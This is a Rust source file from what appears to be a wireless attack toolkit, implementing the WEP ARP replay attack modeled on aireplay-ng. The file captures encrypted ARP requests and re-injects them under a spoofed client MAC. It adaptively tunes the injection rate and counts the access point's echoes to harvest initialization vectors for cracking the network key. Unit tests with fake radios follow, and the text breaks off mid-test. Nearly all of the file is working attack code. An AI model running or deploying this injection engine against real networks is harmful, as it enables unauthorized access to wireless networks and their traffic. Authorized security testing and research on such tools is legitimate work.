//! WEP ARP replay (`aireplay-ng -3`) (`campaigns/wep/arp_replay.py`): the IV
//! workhorse.
//!
//! Re-injects a captured WEP-encrypted ARP request on a loop. The AP can't
//! tell it's a replay (WEP has no replay protection: that absence is *why*
//! this works), so it decrypts and rebroadcasts each one under a FRESH IV.
//! Every rebroadcast is a new unique IV for the cracker. This is the only
//! attack in the suite that actually generates IVs; fake-auth gates it and
//! (later) frag/chopchop only manufacture an ARP to feed it.
//!
//! Only ToDS (client→AP) ARPs are usable seeds. The collector enforces that.
//!
//! Candidate handling (deliberately PATIENT): the AP's rebroadcast of a good
//! ARP can arrive a beat after a single short burst, so judging a candidate on
//! one cycle falsely condemns replayable seeds. Instead each candidate gets a
//! multi-second trial; only a sustained absence of echoes blacklists it.
//! "Replayable" means the AP echoed OUR frame back: we match its rebroadcast
//! on FromDS + broadcast DA + SA==our MAC, NOT that the global IV count
//! happened to rise (another client's traffic must never be mistaken for a
//! working replay). Once the AP echoes one, we lock on and keep replaying it.
//! If a locked winner stalls (likely we got de-associated) we ask fake-auth to
//! re-auth and keep the same seed rather than discarding it.
//!
//! Rate control (climb-with-peak-memory): each 2-second window (> the AP's
//! ~1-2s relay lag) blasts `ctrl_target` injects at the card's full speed,
//! then sleeps the remainder so the rebroadcasts have RX airtime. After each
//! window it climbs the target while the AP's echo rate rises, remembers the
//! best (echo, target), and settles back to it once higher stops helping
//! (re-probing occasionally). A card below the AP's relay ceiling climbs to
//! all-gas; a fast one settles at the knee. The control signal is the AP-echo
//! rate, not the raw IV count.
//!
//! Typed differences (plan §41.9): the baseline's asyncio task becomes the
//! blocking [`WepArpReplay::run`] on the campaign thread, with
//! [`WepArpReplay::run_once`] as one cooperative cycle (the tests drive it
//! directly, mirroring the baseline's `await asyncio.sleep(0)` yield-polling);
//! the echo counter and the active/paused flags live behind an
//! `Arc<Mutex<..>>` because the Phase 6 RX thread delivers into them; the
//! tuning knobs the tests shrink (`_WINDOW_S`, `_CTRL_START`, `_TRIAL_WINDOW`)
//! are plain fields; and the stop log omits the unique-IV count (the engine
//! doesn't hold the store; the baseline reads it through the collector).

use std::collections::BTreeSet;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant};

use wifit3_protocol::mac::{header_len, random_client_mac, str_to_mac};
use wifit3_protocol::packet::Packet;
use wifit3_types::models::AccessPoint;
use wifit3_wireless::radio::RadioInterface;

use super::EngineLog;
use crate::treelog;
use crate::wep::WepStore;
use crate::wep::fake_auth::WepFakeAuth;

const BROADCAST: [u8; 6] = [0xff; 6];

/// Window is 2s (> the AP's ~1-2s relay lag) so a window's echoes are not
/// smeared across separate bursts.
const DEFAULT_WINDOW_S: f64 = 2.0;
/// Kickstart injects per window.
const DEFAULT_CTRL_START: f64 = 100.0;
/// Multiplicative climb step.
const CTRL_GROW: f64 = 1.25;
/// Smoothing on the per-window echo rate the controller acts on.
const CTRL_ECHO_EWMA: f64 = 0.5;
/// Windows to hold at the peak before re-probing the ceiling.
const CTRL_REPROBE_WINDOWS: u32 = 8;
/// Never drop the target below this (keep probing).
const CTRL_MIN_TARGET: f64 = 20.0;
/// Time to keep testing one candidate before judging it.
const DEFAULT_TRIAL_WINDOW: Duration = Duration::from_secs(4);
/// Echoes needed to call a candidate replayable.
const MIN_TRIAL_GAIN: i64 = 1;
/// Winner-stall grace before asking fake-auth to re-auth.
const STALL_REAUTH_AFTER: Duration = Duration::from_secs(2);
/// Winner-stall grace before demoting it.
const STALL_DEMOTE_AFTER: Duration = Duration::from_secs(6);
/// Blacklist cooldown before candidates are retried.
const FAILED_RETRY_COOLDOWN: Duration = Duration::from_secs(20);

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct ArpReplayStats {
    pub injected: u64,
    pub cycles: u64,
}

/// The replay engine's phase (the baseline's state strings, typed).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ReplayState {
    #[default]
    Idle,
    WaitingAuth,
    WaitingArp,
    Testing,
    Replaying,
    Paused,
}

/// The state the RX callback and the campaign thread share.
#[derive(Debug, Default)]
struct ReplayRx {
    active: bool,
    paused: bool,
    echoes: i64,
}

/// ARP-replay loop: patient candidate testing + a climb-with-peak-memory
/// inject-rate controller.
pub struct WepArpReplay {
    bssid: String,
    bssid_bytes: [u8; 6],
    source_mac: [u8; 6],
    log: Option<EngineLog>,

    // Tuning knobs (tests shrink these, mirroring the baseline's attribute
    // overrides).
    window_s: f64,
    ctrl_start: f64,
    trial_window: Duration,

    stats: ArpReplayStats,
    state: ReplayState,
    last_state: Option<ReplayState>,

    // Climb-with-peak-memory controller state (injects per window);
    // `reset_rate_search` seeds it.
    ctrl_target: f64,
    best_echo: f64,
    best_target: f64,
    echo_ewma: f64,
    last_echo_rate: f64,
    ctrl_misses: u32,
    ctrl_climbing: bool,
    ctrl_since_probe: u32,

    // Candidate under test/replay + its trial accounting.
    current: Option<Vec<u8>>,
    winner: Option<Vec<u8>>,
    trial_gain: i64,
    trial_started: Instant,
    stall_started: Option<Instant>,
    reauth_requested: bool,
    failed: BTreeSet<Vec<u8>>,
    failed_at: Option<Instant>,

    inner: Arc<Mutex<ReplayRx>>,
    subscription: Option<u64>,
}

impl WepArpReplay {
    pub fn new(target: AccessPoint, source_mac: Option<[u8; 6]>, log: Option<EngineLog>) -> Self {
        let bssid = target.bssid.to_string();
        let mut engine = Self {
            bssid,
            bssid_bytes: str_to_mac(&target.bssid.to_string()).expect("target bssid"),
            source_mac: source_mac
                .unwrap_or_else(|| random_client_mac().expect("random client mac")),
            log,
            window_s: DEFAULT_WINDOW_S,
            ctrl_start: DEFAULT_CTRL_START,
            trial_window: DEFAULT_TRIAL_WINDOW,
            stats: ArpReplayStats::default(),
            state: ReplayState::Idle,
            last_state: None,
            ctrl_target: DEFAULT_CTRL_START,
            best_echo: 0.0,
            best_target: DEFAULT_CTRL_START,
            echo_ewma: -1.0,
            last_echo_rate: 0.0,
            ctrl_misses: 0,
            ctrl_climbing: true,
            ctrl_since_probe: 0,
            current: None,
            winner: None,
            trial_gain: 0,
            trial_started: Instant::now(),
            stall_started: None,
            reauth_requested: false,
            failed: BTreeSet::new(),
            failed_at: None,
            inner: Arc::new(Mutex::new(ReplayRx::default())),
            subscription: None,
        };
        engine.reset_rate_search();
        engine
    }

    // ---- Lifecycle ----------------------------------------------------------

    /// Arm the engine: fresh stats + rate search + the echo RX watcher. The
    /// loop itself is [`WepArpReplay::run`] on the campaign thread (the
    /// baseline's asyncio task).
    pub fn start(&mut self, iface: &mut dyn RadioInterface) {
        {
            let mut inner = self.inner.lock().unwrap();
            if inner.active {
                return;
            }
            inner.active = true;
            inner.paused = false;
            inner.echoes = 0;
        }
        self.stats = ArpReplayStats::default();
        // Fresh rate search each session.
        self.reset_rate_search();
        // Watch for the AP echoing our replays back: the "replayable" signal.
        let state = Arc::clone(&self.inner);
        let source_mac = self.source_mac;
        let id = iface
            .register_rx_callback(Arc::new(move |pkt: Packet| rx_echo(&state, source_mac, pkt)));
        self.subscription = Some(id);
        tracing::info!("[WEP-ARP] Replay started on {}", self.bssid);
    }

    /// Ask the loop to wind down (no iface needed: the campaign thread owns
    /// it while `run` borrows it).
    pub fn request_stop(&self) {
        self.inner.lock().unwrap().active = false;
    }

    /// Tear down the RX watcher and report the tally.
    pub fn stop(&mut self, iface: &mut dyn RadioInterface) -> ArpReplayStats {
        let stats = {
            let mut inner = self.inner.lock().unwrap();
            if !inner.active {
                return self.stats;
            }
            inner.active = false;
            self.state = ReplayState::Idle;
            self.stats
        };
        if let Some(id) = self.subscription.take() {
            iface.unregister_rx_callback(id);
        }
        tracing::info!("[WEP-ARP] Replay stopped: {} injected.", stats.injected);
        stats
    }

    /// Halt TX without tearing down, for the chopchop sub-mode that needs
    /// exclusive use of the radio.
    pub fn pause(&self) {
        self.inner.lock().unwrap().paused = true;
    }

    pub fn resume(&self) {
        self.inner.lock().unwrap().paused = false;
    }

    pub fn is_active(&self) -> bool {
        self.inner.lock().unwrap().active
    }

    fn is_paused(&self) -> bool {
        self.inner.lock().unwrap().paused
    }

    pub fn state(&self) -> ReplayState {
        self.state
    }

    pub fn stats_snapshot(&self) -> ArpReplayStats {
        self.stats
    }

    pub fn winner(&self) -> Option<&[u8]> {
        self.winner.as_deref()
    }

    pub fn failed_candidates(&self) -> &BTreeSet<Vec<u8>> {
        &self.failed
    }

    pub fn echo_count(&self) -> i64 {
        self.inner.lock().unwrap().echoes
    }

    /// The controller's chosen injection rate, packets/second (target injects
    /// per window).
    pub fn target_pps(&self) -> f64 {
        if self.window_s > 0.0 { self.ctrl_target / self.window_s } else { self.ctrl_target }
    }

    // ---- Candidate selection ------------------------------------------------

    /// First not-blacklisted candidate (winner handling is in the loop).
    fn next_candidate(&mut self, candidates: &[Vec<u8>]) -> Option<Vec<u8>> {
        if !self.failed.is_empty()
            && self.failed_at.is_some_and(|at| at.elapsed() > FAILED_RETRY_COOLDOWN)
        {
            self.failed.clear();
        }
        candidates.iter().find(|cand| !self.failed.contains(*cand)).cloned()
    }

    fn begin_trial(&mut self, cand: Vec<u8>) {
        self.current = Some(cand.clone());
        self.trial_gain = 0;
        self.trial_started = Instant::now();
        self.stall_started = None;
        self.reauth_requested = false;
        self.log_line(treelog::branch(&format!("testing ARP ({} B)…", cand.len())));
    }

    // ---- Replay loop --------------------------------------------------------

    /// The blocking `_replay_loop`: run on the campaign thread until
    /// [`WepArpReplay::request_stop`] (or `stop`).
    pub fn run(
        &mut self,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
        store: &dyn WepStore,
        stop: &AtomicBool,
    ) {
        while self.is_active() && !stop.load(Ordering::SeqCst) {
            if !self.run_once(iface, fake_auth, store) {
                break;
            }
        }
    }

    /// One cooperative cycle of the loop (the baseline's one
    /// `await asyncio.sleep(0)` yield): false once the engine should stop
    /// looping. The campaign's crack cadence and the tests drive this
    /// directly, like the baseline's yield-polling loops.
    pub fn run_once(
        &mut self,
        iface: &mut dyn RadioInterface,
        fake_auth: &mut WepFakeAuth,
        store: &dyn WepStore,
    ) -> bool {
        if !self.is_active() {
            return false;
        }
        if self.is_paused() {
            self.set_state(ReplayState::Paused);
            thread::sleep(Duration::from_millis(200));
            return true;
        }

        // Find an ARP to replay FIRST.
        if let Some(winner) = self.winner.clone() {
            self.current = Some(winner);
        } else {
            let candidates = store.arp_candidates(&self.bssid);
            match self.next_candidate(&candidates) {
                None => {
                    self.set_state(ReplayState::WaitingArp);
                    thread::sleep(Duration::from_millis(300));
                    return true;
                }
                Some(cand) => {
                    if self.current.as_ref() != Some(&cand) {
                        self.begin_trial(cand);
                    }
                }
            }
        }

        // We have something to send, now (lazily) associate.
        if !fake_auth.ensure_associated(iface) {
            self.set_state(ReplayState::WaitingAuth);
            thread::sleep(Duration::from_millis(300));
            return true;
        }

        let current = self.current.clone().expect("current set before burst");
        let gain = self.burst_window(&current, iface);
        self.trial_gain += gain;
        self.judge(gain, fake_auth);
        self.maybe_adjust_rate();
        true
    }

    /// Re-address a captured WEP ARP into a ToDS frame sourced from our
    /// associated MAC, reusing its (cleartext-headed) encrypted body verbatim.
    fn build_replay_frame(&self, captured: &[u8]) -> Option<Vec<u8>> {
        if captured.len() < 28 {
            return None;
        }
        let hdr = header_len(captured[0], captured[1]);
        let body = &captured[hdr..]; // IV(3)+KeyID(1)+ciphertext+ICV
        if body.len() < 8 {
            return None;
        }
        let mut out = vec![0x08, 0x41]; // Data, ToDS=1, Protected=1
        out.extend_from_slice(&[0x00, 0x00]); // Duration
        out.extend_from_slice(&self.bssid_bytes); // Addr1 = BSSID (RA)
        out.extend_from_slice(&self.source_mac); // Addr2 = us (associated TA/SA)
        out.extend_from_slice(&BROADCAST); // Addr3 = broadcast (DA)
        out.extend_from_slice(&[0x00, 0x00]); // Seq (hardware fills)
        out.extend_from_slice(body);
        Some(out)
    }

    /// One window: blast `ctrl_target` injects at the card's full speed, then
    /// sleep the remainder so the AP's rebroadcasts (our IVs) have RX
    /// airtime. Returns the AP-echo gain (the verdict + control signal). No
    /// fixed duty cap: the controller keeps the target bounded, and a card
    /// that cannot inject the target within the window simply runs all-gas.
    fn burst_window(&mut self, cand: &[u8], iface: &mut dyn RadioInterface) -> i64 {
        let Some(frame) = self.build_replay_frame(cand) else {
            // Malformed capture: blacklist and move on.
            self.failed.insert(cand.to_vec());
            self.current = None;
            return 0;
        };
        let echoes_before = self.inner.lock().unwrap().echoes;
        let started = Instant::now();
        let mut sent = 0u64;
        for _ in 0..(self.ctrl_target.round() as usize) {
            // Stop if torn down, or (safety) if the burst has run 2x the
            // window. A slow card at a high target just runs all-gas; the
            // guard only bounds a pathological overrun.
            if !self.is_active()
                || (self.window_s > 0.0
                    && started.elapsed() >= Duration::from_secs_f64(2.0 * self.window_s))
            {
                break;
            }
            match iface.send_no_wait(&frame) {
                Ok(()) => {
                    self.stats.injected += 1;
                    sent += 1;
                }
                Err(error) => {
                    tracing::error!(
                        "[WEP-ARP] failed to send frame during burst (sent={sent}): {error}"
                    );
                    break;
                }
            }
        }
        let send_dt = started.elapsed().as_secs_f64().max(1e-3); // burst only: the hardware cap
        // Clamp before the conversion: a zero-length window (tests) makes the
        // remainder negative.
        let listen = Duration::from_secs_f64((self.window_s - send_dt).max(0.0));
        thread::sleep(listen); // listen: RX airtime for the echoes
        let window_dt = started.elapsed().as_secs_f64().max(1e-3);
        self.stats.cycles += 1;
        let echo_gain = self.inner.lock().unwrap().echoes - echoes_before;
        self.last_echo_rate = echo_gain as f64 / window_dt; // the controller's objective
        echo_gain
    }

    /// Decide what to do with the current candidate based on its trial.
    fn judge(&mut self, gain: i64, fake_auth: &WepFakeAuth) {
        let is_winner = self.current == self.winner;

        if is_winner {
            self.set_state(ReplayState::Replaying);
            if gain > 0 {
                self.stall_started = None;
                self.reauth_requested = false;
                return;
            }
            // Winner went quiet, likely we got de-associated. Give grace period.
            let now = Instant::now();
            if self.stall_started.is_none() {
                self.stall_started = Some(now);
            }
            let stalled = now.saturating_duration_since(self.stall_started.expect("set above"));
            if stalled > STALL_REAUTH_AFTER && !self.reauth_requested {
                self.reauth_requested = true;
                fake_auth.request_reauth();
                self.log_line(treelog::branch(&format!(
                    "{} [dim](re-authenticating)[/dim]",
                    treelog::on_orange("Replay stalled")
                )));
            }
            if stalled > STALL_DEMOTE_AFTER {
                self.winner = None;
                self.current = None;
                self.reset_rate_search(); // don't leave the next search pinned at a high rate
            }
            return;
        }

        // Testing a candidate: it's replayable once the AP has echoed it
        // MIN_TRIAL_GAIN.
        self.set_state(ReplayState::Testing);
        if self.trial_gain >= MIN_TRIAL_GAIN {
            self.winner = self.current.clone();
            if let Some(current) = &self.current {
                self.failed.remove(current);
            }
            self.log_line(treelog::branch("[green]replayable[/green]: replaying for IVs"));
        } else if self.trial_started.elapsed() >= self.trial_window {
            let failed_len = self.current.as_ref().map_or(0, Vec::len);
            if let Some(current) = self.current.take() {
                self.failed.insert(current);
            }
            self.failed_at = Some(Instant::now());
            self.log_line(treelog::branch(&format!(
                "{} [dim]({failed_len} B; AP never echoed it)[/dim]",
                treelog::on_orange("Not replayable")
            )));
        }
    }

    /// Reset the rate controller to its start state. Used by start() and on
    /// winner-demote so a stalled session re-climbs from the low kickstart
    /// instead of staying pinned high.
    fn reset_rate_search(&mut self) {
        self.ctrl_target = self.ctrl_start;
        self.best_echo = 0.0;
        self.best_target = self.ctrl_start;
        self.echo_ewma = -1.0;
        self.ctrl_misses = 0;
        self.ctrl_climbing = true;
        self.ctrl_since_probe = 0;
    }

    /// Climb-with-peak-memory, once per window while replaying. Push the
    /// target up while the (smoothed) AP-echo rate rises; remember the best
    /// (echo, target); when higher stops helping, settle back to the best and
    /// hold, re-probing every CTRL_REPROBE_WINDOWS. echoes → 0 drives the
    /// target toward the floor, never toward max (so a dead AP can't cause a
    /// runaway).
    fn maybe_adjust_rate(&mut self) {
        if self.state != ReplayState::Replaying {
            return;
        }
        let er = self.last_echo_rate;
        self.echo_ewma = if self.echo_ewma < 0.0 {
            er
        } else {
            CTRL_ECHO_EWMA * er + (1.0 - CTRL_ECHO_EWMA) * self.echo_ewma
        };
        self.ctrl_since_probe += 1;
        if self.ctrl_climbing {
            if self.echo_ewma > self.best_echo * 1.03 {
                // higher helped: remember + keep climbing
                self.best_echo = self.echo_ewma;
                self.best_target = self.ctrl_target;
                self.ctrl_misses = 0;
                self.ctrl_target *= CTRL_GROW;
            } else {
                self.ctrl_misses += 1; // no gain; tolerate one lagged window
                if self.ctrl_misses >= 2 {
                    self.ctrl_target = self.best_target; // settle back at the peak
                    self.ctrl_climbing = false;
                    self.ctrl_misses = 0;
                    self.ctrl_since_probe = 0;
                } else {
                    self.ctrl_target *= CTRL_GROW;
                }
            }
        } else {
            self.ctrl_target = self.best_target; // hold at the peak
            if self.ctrl_since_probe >= CTRL_REPROBE_WINDOWS {
                self.ctrl_climbing = true; // re-probe the ceiling
                self.ctrl_since_probe = 0;
            }
        }
        let ceiling = self.best_target * 4.0 + 200.0;
        self.ctrl_target = CTRL_MIN_TARGET.max(self.ctrl_target.min(ceiling));
    }

    // ---- Logging ------------------------------------------------------------

    /// Set the current state; log only on a real transition (no spam).
    fn set_state(&mut self, state: ReplayState) {
        self.state = state;
        if self.last_state == Some(state) {
            return;
        }
        self.last_state = Some(state);
        if state == ReplayState::WaitingArp {
            self.log_line(treelog::branch("waiting for an ARP to replay"));
        }
    }

    fn log_line(&mut self, message: String) {
        if let Some(log) = &self.log {
            log(message);
        }
    }
}

/// Count the AP echoing one of OUR replays: the "replayable" signal (the
/// baseline's `_rx_cb`, running on the Phase 6 RX thread).
fn rx_echo(state: &Mutex<ReplayRx>, source_mac: [u8; 6], pkt: Packet) {
    let mut inner = state.lock().unwrap();
    if !inner.active || inner.paused {
        return;
    }
    let frame = &pkt.base.raw;
    if frame.len() < 22 {
        return;
    }
    let (fc0, fc1) = (frame[0], frame[1]);
    if ((fc0 >> 2) & 0x03) != 2 {
        return; // not data
    }
    if fc1 & 0x40 == 0 {
        return; // not Protected (WEP)
    }
    if fc1 & 0x02 == 0 || fc1 & 0x01 != 0 {
        return; // need FromDS, not ToDS
    }
    if frame[4..10] != BROADCAST {
        return; // Addr1 (DA) not broadcast
    }
    if frame[16..22] != source_mac {
        return; // Addr3 (SA) not us
    }
    inner.echoes += 1;
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeMap;
    use std::sync::atomic::AtomicU64;

    use wifit3_protocol::packet::{PacketBase, PacketBody};
    use wifit3_types::newtypes::{Bssid, Channel};
    use wifit3_wireless::radio::RxCallback;

    const BSSID: &str = "11:22:33:44:55:66";
    const BSSID_BYTES: [u8; 6] = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];
    const SELF_MAC: [u8; 6] = [0x02, 0x00, 0x00, 0x00, 0x00, 0x01];

    // Captured frames: FC = Data/FromDS/Protected (08 42), 24-byte header,
    // then a body whose first byte marks the candidate.
    fn captured(marker: u8, body_len: usize) -> Vec<u8> {
        let mut frame = vec![0x08, 0x42];
        frame.extend(std::iter::repeat_n(0x00, 22));
        frame.extend(std::iter::repeat_n(marker, body_len));
        frame
    }

    fn good() -> Vec<u8> {
        captured(0xaa, 44)
    }
    fn bad() -> Vec<u8> {
        captured(0xbb, 44)
    }

    /// An AP rebroadcast of our replay: Data/FromDS/Protected, DA=broadcast,
    /// Addr3(SA)=our MAC, fresh IV: the signature `rx_echo` matches.
    fn echo_frame() -> Vec<u8> {
        let mut frame = vec![0x08, 0x42, 0x00, 0x00];
        frame.extend_from_slice(&BROADCAST); // Addr1 (DA) = broadcast
        frame.extend_from_slice(&BSSID_BYTES); // Addr2 = BSSID/TA
        frame.extend_from_slice(&SELF_MAC); // Addr3 (SA) = us
        frame.extend_from_slice(&[0x00, 0x00]); // Seq
        frame.extend_from_slice(&[0x11, 0x22, 0x33, 0x04]); // IV(3) + KeyID(1)
        frame
    }

    /// A raw-only Packet: the echo matcher reads `base.raw` alone (the
    /// baseline hands `_rx_cb` a SimpleNamespace(raw=...)).
    fn raw_packet(raw: Vec<u8>) -> Packet {
        Packet {
            base: PacketBase {
                type_label: "wep_data".to_string(),
                type_id: 2,
                subtype_id: 0,
                bssid: BSSID.to_string(),
                source: String::new(),
                dest: String::new(),
                to_ds: false,
                from_ds: true,
                rssi: -40,
                raw,
                ssid: None,
                ssid_bytes: None,
            },
            body: PacketBody::WepData { iv: None, cipher: None },
        }
    }

    /// Yields IVs based on the re-addressed frame's body marker (frame[24]).
    ///
    /// `echo` controls whether a good-marker candidate also elicits a
    /// synthetic AP echo (the `rx_echo` signal). echo=false models IV churn
    /// from ANOTHER station (e.g. a phone): the global count rises but the AP
    /// never echoes OURS.
    struct FakeCollector {
        marker_yields: BTreeMap<u8, u64>,
        candidates: Vec<Vec<u8>>,
        echo: bool,
        unique: AtomicU64,
    }

    impl FakeCollector {
        fn new(marker_yields: &[(u8, u64)], candidates: Vec<Vec<u8>>, echo: bool) -> Self {
            Self {
                marker_yields: marker_yields.iter().copied().collect(),
                candidates,
                echo,
                unique: AtomicU64::new(0),
            }
        }
        fn on_send(&self, frame: &[u8]) {
            if frame.len() > 24 {
                if let Some(yielded) = self.marker_yields.get(&frame[24]) {
                    self.unique.fetch_add(*yielded, Ordering::SeqCst);
                }
            }
        }
        /// Whether the AP would echo this replay (keyed on the same body
        /// marker as IV yield).
        fn echoes(&self, frame: &[u8]) -> bool {
            self.echo
                && frame.len() > 24
                && self.marker_yields.get(&frame[24]).copied().unwrap_or(0) > 0
        }
    }

    impl WepStore for FakeCollector {
        fn arp_candidates(&self, _bssid: &str) -> Vec<Vec<u8>> {
            self.candidates.clone()
        }
        fn unique_count(&self, _bssid: &str) -> u64 {
            self.unique.load(Ordering::SeqCst)
        }
        fn chop_candidates(&self, _bssid: &str) -> Vec<Vec<u8>> {
            Vec::new()
        }
    }

    /// A recording interface: sends feed the collector and (when the
    /// candidate is replayable) deliver the synthetic AP echo through the
    /// registered RX callbacks — exactly the baseline's `_send` stub.
    #[derive(Clone)]
    struct ReplayIface {
        collector: Arc<FakeCollector>,
        subs: Arc<Mutex<Vec<RxCallback>>>,
    }

    impl ReplayIface {
        fn new(collector: FakeCollector) -> Self {
            Self { collector: Arc::new(collector), subs: Arc::new(Mutex::new(Vec::new())) }
        }
        fn deliver(&self, pkt: Packet) {
            for callback in self.subs.lock().unwrap().iter() {
                callback(pkt.clone());
            }
        }
        fn sub_count(&self) -> usize {
            self.subs.lock().unwrap().len()
        }
    }

    impl RadioInterface for ReplayIface {
        fn current_channel(&self) -> Channel {
            Channel::new(6)
        }
        fn set_channel(&mut self, _channel: Channel) -> std::io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.collector.on_send(frame);
            if self.collector.echoes(frame) {
                self.deliver(raw_packet(echo_frame()));
            }
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
    }

    fn target() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(6);
        ap
    }

    fn collector() -> (Arc<Mutex<Vec<String>>>, EngineLog) {
        let lines: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let sink_lines = lines.clone();
        (lines, Arc::new(move |message: String| sink_lines.lock().unwrap().push(message)))
    }

    /// An engine with the test's instant-cycle tuning (tiny per-window inject
    /// count + zero-length window), mirroring the baseline's `_replay` helper.
    fn replay(collector: FakeCollector, log: Option<EngineLog>) -> (WepArpReplay, ReplayIface) {
        let iface = ReplayIface::new(collector);
        let mut engine = WepArpReplay::new(target(), Some(SELF_MAC), log);
        engine.window_s = 0.0;
        engine.ctrl_target = 4.0;
        engine.ctrl_start = 4.0;
        (engine, iface)
    }

    /// A fake-auth forced to the given phase (the baseline's
    /// `fa.state = "associated"` / `"failed"` + backoff).
    fn fake_auth(associated: bool) -> WepFakeAuth {
        let auth = WepFakeAuth::new(target(), Some(SELF_MAC), Duration::from_millis(5), None);
        if associated {
            auth.testing_force_associated();
        } else {
            auth.testing_force_failed_backoff();
        }
        auth
    }

    /// Drive `run_once` until `done` or a bounded number of cycles (the
    /// baseline's `r.start()` + yield-polling).
    fn pump(
        engine: &mut WepArpReplay,
        iface: &mut ReplayIface,
        auth: &mut WepFakeAuth,
        store: &dyn WepStore,
        done: impl Fn(&WepArpReplay) -> bool,
    ) {
        engine.start(iface);
        for _ in 0..400 {
            if done(engine) {
                return;
            }
            engine.run_once(iface, auth, store);
        }
    }

    // ---- log shapes + frame re-addressing ------------------------------------

    #[test]
    fn begin_trial_log_includes_candidate_byte_count() {
        // User-visible event log should show the trial candidate's byte
        // length, helps spot FCS-padded or mis-classified candidates.
        let (logs, log) = collector();
        let (mut engine, _iface) = replay(FakeCollector::new(&[], vec![], true), Some(log));
        let cand = captured(0xaa, 44); // 68 B
        engine.begin_trial(cand);
        assert!(logs.lock().unwrap().iter().any(|line| line.contains("(68 B)")));
    }

    #[test]
    fn replayable_is_logged() {
        // The 'replayable' branch on judge() also names the byte count so the
        // user can confirm which length succeeded.
        let (logs, log) = collector();
        let (mut engine, _iface) = replay(FakeCollector::new(&[], vec![], true), Some(log));
        let auth = fake_auth(true);
        let cand = captured(0xcc, 44); // 68 B
        engine.current = Some(cand);
        engine.trial_gain = MIN_TRIAL_GAIN; // immediate winner
        engine.judge(MIN_TRIAL_GAIN, &auth);
        assert!(logs.lock().unwrap().iter().any(|line| line.contains("replayable")));
    }

    #[test]
    fn failed_to_replay_leaf_includes_byte_count() {
        // The blacklist branch on judge() also names the byte count.
        let (logs, log) = collector();
        let (mut engine, _iface) = replay(FakeCollector::new(&[], vec![], true), Some(log));
        let auth = fake_auth(true);
        let cand = captured(0xdd, 60); // 84 B
        engine.current = Some(cand);
        engine.trial_gain = 0;
        engine.trial_started = Instant::now() - DEFAULT_TRIAL_WINDOW - Duration::from_secs(1);
        engine.judge(0, &auth);
        let lines = logs.lock().unwrap();
        assert!(
            lines.iter().any(|line| line.contains("(84 B;") && line.contains("Not replayable"))
        );
    }

    #[test]
    fn build_replay_frame_readdresses_to_tods() {
        let (engine, _iface) = replay(FakeCollector::new(&[], vec![], true), None);
        let captured =
            [vec![0x08, 0x42], vec![0x00; 22], vec![0x03, 0xff, 0x00, 0x00], vec![0xde; 40]]
                .concat();
        let out = engine.build_replay_frame(&captured).expect("re-addressed");
        assert_eq!(&out[0..2], &[0x08, 0x41]); // ToDS + Protected
        assert_eq!(&out[4..10], &BSSID_BYTES); // Addr1 = BSSID
        assert_eq!(&out[10..16], &SELF_MAC); // Addr2 = our MAC
        assert_eq!(&out[16..22], &BROADCAST); // Addr3 = broadcast
        assert_eq!(&out[24..], &captured[24..]); // encrypted body preserved
    }

    // ---- the loop (patient candidate testing) ----------------------------------

    #[test]
    fn locks_onto_yielding_candidate() {
        let coll = FakeCollector::new(&[(0xaa, 5), (0xbb, 0)], vec![bad(), good()], true);
        let (mut engine, mut iface) = replay(coll, None);
        engine.trial_window = Duration::ZERO;
        let mut auth = fake_auth(true);
        let store = iface.collector.clone();

        pump(&mut engine, &mut iface, &mut auth, store.as_ref(), |engine| {
            engine.winner().is_some()
        });

        assert!(engine.winner().is_some());
        assert_eq!(engine.winner(), Some(good().as_slice()));
        assert!(engine.failed_candidates().contains(&bad()));
    }

    #[test]
    fn patient_does_not_blacklist_before_trial_window() {
        let coll = FakeCollector::new(&[(0xaa, 0)], vec![good()], true); // yields nothing *so far*
        let (mut engine, mut iface) = replay(coll, None);
        engine.trial_window = Duration::from_secs(999);
        let mut auth = fake_auth(true);
        let store = iface.collector.clone();

        pump(&mut engine, &mut iface, &mut auth, store.as_ref(), |_| false);

        assert!(!engine.failed_candidates().contains(&good()));
    }

    #[test]
    fn iv_churn_without_echo_is_not_replayable() {
        // The regression: another client's IVs (a phone) bump the global
        // count, but the AP never echoes OUR frame. The candidate must NOT be
        // promoted: it gets blacklisted once the trial window elapses.
        let coll = FakeCollector::new(&[(0xaa, 5)], vec![good()], false); // IVs rise, no echo
        let (mut engine, mut iface) = replay(coll, None);
        engine.trial_window = Duration::ZERO;
        let mut auth = fake_auth(true);
        let store = iface.collector.clone();

        pump(&mut engine, &mut iface, &mut auth, store.as_ref(), |engine| {
            engine.failed_candidates().contains(&good())
        });

        assert!(engine.winner().is_none());
        assert!(engine.failed_candidates().contains(&good()));
    }

    #[test]
    fn paused_echo_does_not_count() {
        // A ChopChop relay shares our source_mac and matches the echo
        // signature; arriving while replay is paused it must NOT count (the
        // pause gate), but the SAME frame counts once resumed, proving it's
        // the gate, not a signature mismatch, that dropped it.
        let coll = FakeCollector::new(&[(0xaa, 5)], vec![good()], true);
        let (mut engine, mut iface) = replay(coll, None);
        engine.start(&mut iface);
        engine.pause();
        let before = engine.echo_count();
        iface.deliver(raw_packet(echo_frame()));
        assert_eq!(engine.echo_count(), before); // dropped while paused
        engine.resume();
        iface.deliver(raw_packet(echo_frame()));
        assert_eq!(engine.echo_count(), before + 1); // counted once unpaused
        engine.stop(&mut iface);
    }

    #[test]
